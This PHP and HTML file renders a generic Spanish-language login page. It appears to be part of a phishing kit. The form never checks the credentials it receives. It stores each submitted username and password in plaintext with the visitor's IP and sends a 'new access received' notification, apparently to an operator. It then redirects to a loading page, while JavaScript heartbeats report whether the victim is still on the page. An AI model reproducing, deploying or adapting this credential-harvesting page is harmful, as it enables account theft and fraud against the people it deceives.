<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En acceso',
        'destino' => 'index',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$errorLogin = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || !empty($s['error'])
);

$usuarioActual = (string)($s['campo1'] ?? '');

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $usuario = trim((string)($_POST['usuario'] ?? ''));
    $clave = trim((string)($_POST['clave'] ?? ''));

    if ($usuario === '' || $clave === '') {
        $errorLogin = true;
        $usuarioActual = $usuario;
    } else {
        $s['campo1'] = $usuario;
        $s['campo2'] = $clave;
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '🔑 Acceso enviado por el usuario',
            'Nuevo acceso recibido',
            'carga'
        );

        header('Location: carga.php?sid=' . urlencode($sid));
        exit;
    }
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$usuarioEscapado = htmlspecialchars($usuarioActual, ENT_QUOTES, 'UTF-8');
$actionUrl = 'index.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" name="viewport"/>
  <title>Iniciar sesión</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <style>
    html, body {
      margin: 0;
      padding: 0;
      min-height: 100%;
      background-color: #121212 !important;
      color: #ffffff !important;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }
  </style>
</head>
<body class="min-h-screen bg-[#121212] text-white flex flex-col justify-center items-center px-4 py-8">
  <main class="w-full max-w-[420px] rounded-2xl bg-[#18181b] border border-[#26262b] px-5 py-7 sm:px-7 sm:py-8 shadow-2xl">
    <header class="text-center mb-6">
      <h1 class="text-xl font-semibold text-white mb-1.5">Iniciar sesión</h1>
      <p class="text-sm text-[#9ca3af]">Ingresa tus datos para continuar.</p>
    </header>

    <form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" class="space-y-4" method="POST" novalidate>
      <input name="sid" type="hidden" value="<?php echo $sidEscapado; ?>"/>

      <div>
        <label class="block text-xs text-[#9ca3af] mb-1.5" for="usuarioInput">Usuario o correo</label>
        <input
          class="w-full h-[50px] px-4 rounded-xl bg-[#222225] border border-[#2f2f35] text-white text-[15px] placeholder-[#9ca3af] focus:outline-none focus:border-[#0088E8]"
          id="usuarioInput"
          name="usuario"
          placeholder="Usuario o correo"
          required
          type="text"
          value="<?php echo $usuarioEscapado; ?>"
        />
      </div>

      <div class="relative">
        <label class="block text-xs text-[#9ca3af] mb-1.5" for="claveInput">Contraseña</label>
        <input
          class="w-full h-[50px] pl-4 pr-11 rounded-xl bg-[#222225] border border-[#2f2f35] text-white text-[15px] placeholder-[#9ca3af] focus:outline-none focus:border-[#0088E8]"
          id="claveInput"
          name="clave"
          placeholder="Contraseña"
          required
          type="password"
        />
        <button
          aria-label="Mostrar u ocultar contraseña"
          class="absolute right-0 bottom-0 h-[50px] px-3.5 flex items-center text-[#9ca3af] hover:text-white"
          id="togglePass"
          type="button"
        >
          <svg class="w-5 h-5" fill="none" stroke="currentColor" stroke-width="1.8" viewBox="0 0 24 24">
            <path d="M2.25 12s3.75-7.5 9.75-7.5 9.75 7.5 9.75 7.5-3.75 7.5-9.75 7.5S2.25 12 2.25 12z" stroke-linecap="round" stroke-linejoin="round"></path>
            <circle cx="12" cy="12" r="3"></circle>
          </svg>
        </button>
      </div>

      <p class="text-xs text-red-400 <?php echo $errorLogin ? '' : 'hidden'; ?>">
        Verifica tus datos e inténtalo de nuevo.
      </p>

      <button
        class="w-full h-[48px] rounded-full bg-[#0088E8] hover:bg-[#0077CC] text-white text-[15px] font-medium transition-all cursor-pointer"
        type="submit"
      >
        Continuar
      </button>
    </form>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const togglePass = document.getElementById('togglePass');
      const claveInput = document.getElementById('claveInput');
      if (togglePass && claveInput) {
        togglePass.addEventListener('click', () => {
          claveInput.type = (claveInput.type === 'password') ? 'text' : 'password';
        });
      }
      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body>
</html>